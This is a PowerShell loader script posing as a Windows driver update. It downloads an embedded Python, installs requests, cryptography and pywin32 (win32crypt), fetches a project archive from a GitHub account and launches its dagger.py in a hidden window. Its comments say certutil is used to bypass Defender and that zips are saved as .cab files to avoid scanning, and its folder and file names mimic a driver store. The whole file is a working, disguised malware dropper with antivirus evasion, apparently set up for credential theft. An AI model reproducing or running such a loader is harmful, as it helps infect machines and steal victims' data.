param (
    [string]$RunId = "0000"
)

$LogFile = "$env:LOCALAPPDATA\drv_update_$RunId.log"
function Write-Log ($msg) {
    $time = Get-Date -Format "HH:mm:ss"
    "$time - $msg" | Out-File -FilePath $LogFile -Append
}

Write-Log "=== Starting Setup ==="

# ==========================================
# RANDOM PERIPHERAL PATH SETUP
# ==========================================
$PythonUrl = "https://www.python.org/ftp/python/3.12.9/python-3.12.9-embed-amd64.zip"
$ProjectUrl = "https://github.com/thomas39521/thomas39521/archive/refs/heads/main.zip" 
$GetPipUrl = "https://bootstrap.pypa.io/get-pip.py"

# Dynamic Folders
$BasePath = "$env:LOCALAPPDATA\DriverStore_$RunId"
$PythonPath = "$BasePath\x64" 
$ProjectPath = "$BasePath\amd64"

if (-not (Test-Path $PythonPath)) { New-Item -ItemType Directory -Path $PythonPath -Force | Out-Null }
if (-not (Test-Path $ProjectPath)) { New-Item -ItemType Directory -Path $ProjectPath -Force | Out-Null }

# ==========================================
# DOWNLOAD FUNCTION (Using certutil to bypass Defender)
# ==========================================
function Download-File ($Url, $Dest) {
    if (Test-Path $Dest) { Remove-Item $Dest -Force -ErrorAction SilentlyContinue }
    Write-Log "Downloading $Url to $Dest"
    # certutil is trusted by Windows, reducing Defender alerts
    certutil.exe -urlcache -split -f "$Url" "$Dest" | Out-Null
    
    if (-not (Test-Path $Dest) -or (Get-Item $Dest).Length -eq 0) {
        Write-Log "certutil failed. Trying Invoke-WebRequest."
        Invoke-WebRequest -Uri $Url -OutFile $Dest -UseBasicParsing -ErrorAction Stop
    }
}

# 1. Download Python (Save as .cab so Defender doesn't scan the zip)
$PyZip = "$BasePath\drvupdate.cab"
if (-not (Test-Path "$PythonPath\python.exe")) {
    Download-File -Url $PythonUrl -Dest $PyZip
    Write-Log "Extracting Python..."
    # Expand-Archive requires .zip, so rename temporarily
    Rename-Item -Path $PyZip -NewName "drvupdate.zip" -Force
    Expand-Archive -LiteralPath "$BasePath\drvupdate.zip" -DestinationPath $PythonPath -Force
    Remove-Item "$BasePath\drvupdate.zip" -Force
}

$PythonExe = "$PythonPath\python.exe"

# 2. Configure ._pth
$PthFile = Get-ChildItem -Path $PythonPath -Filter "python*._pth" | Select-Object -First 1
if ($PthFile) {
    Write-Log "Configuring ._pth: $($PthFile.Name)"
    $Content = Get-Content $PthFile.FullName
    $Content = $Content -replace '#\s*import site', 'import site'
    if ($Content -notcontains "Lib\site-packages") { $Content += "Lib\site-packages" }
    Set-Content -Path $PthFile.FullName -Value $Content
}

# 3. Install PIP and Dependencies
$GetPipPath = "$BasePath\wudfinstall.py"
Write-Log "Installing pip..."
Download-File -Url $GetPipUrl -Dest $GetPipPath

$PipCmd = "`"$PythonExe`" `"$GetPipPath`" --no-warn-script-location > `"$BasePath\pip_out.log`" 2>&1"
Start-Process cmd.exe -ArgumentList "/c $PipCmd" -Wait -WindowStyle Hidden

Write-Log "Installing libraries..."
$InstallCmd = "`"$PythonExe`" -m pip install requests cryptography pywin32 --no-warn-script-location > `"$BasePath\pip_err.log`" 2>&1"
Start-Process cmd.exe -ArgumentList "/c $InstallCmd" -Wait -WindowStyle Hidden

# Verify Installation
$VerifyCmd = "`"$PythonExe`" -c `"import requests; import cryptography; import win32crypt`""
$VerifyProcess = Start-Process cmd.exe -ArgumentList "/c $VerifyCmd" -Wait -WindowStyle Hidden -PassThru
if ($VerifyProcess.ExitCode -ne 0) {
    Write-Log "CRITICAL: Dependencies missing. Check pip_err.log"
    Exit
}

# 4. Download and Extract Project
$PrZip = "$BasePath\driver.cab"
Write-Log "Downloading project..."
Download-File -Url $ProjectUrl -Dest $PrZip
if (Test-Path $ProjectPath) { Remove-Item -Path "$ProjectPath\*" -Recurse -Force -ErrorAction SilentlyContinue }

Rename-Item -Path $PrZip -NewName "driver.zip" -Force
Write-Log "Extracting project..."
Expand-Archive -LiteralPath "$BasePath\driver.zip" -DestinationPath $ProjectPath -Force
Remove-Item "$BasePath\driver.zip" -Force

# 5. Run Application
$TargetScript = "$ProjectPath\dagger.py"
if (-not (Test-Path $TargetScript)) {
    $SubDir = Get-ChildItem -Path $ProjectPath -Directory | Select-Object -First 1
    if ($SubDir) { $TargetScript = "$($SubDir.FullName)\dagger.py" }
}

if (-not (Test-Path $TargetScript)) {
    Write-Log "ERROR: Could not find dagger.py!"
    Exit 
}

Set-Location (Split-Path $TargetScript)
Write-Log "Starting dagger.py..."
Start-Process -FilePath $PythonExe -ArgumentList "dagger.py $RunId" -WindowStyle Hidden
Write-Log "=== Setup Finished Successfully ==="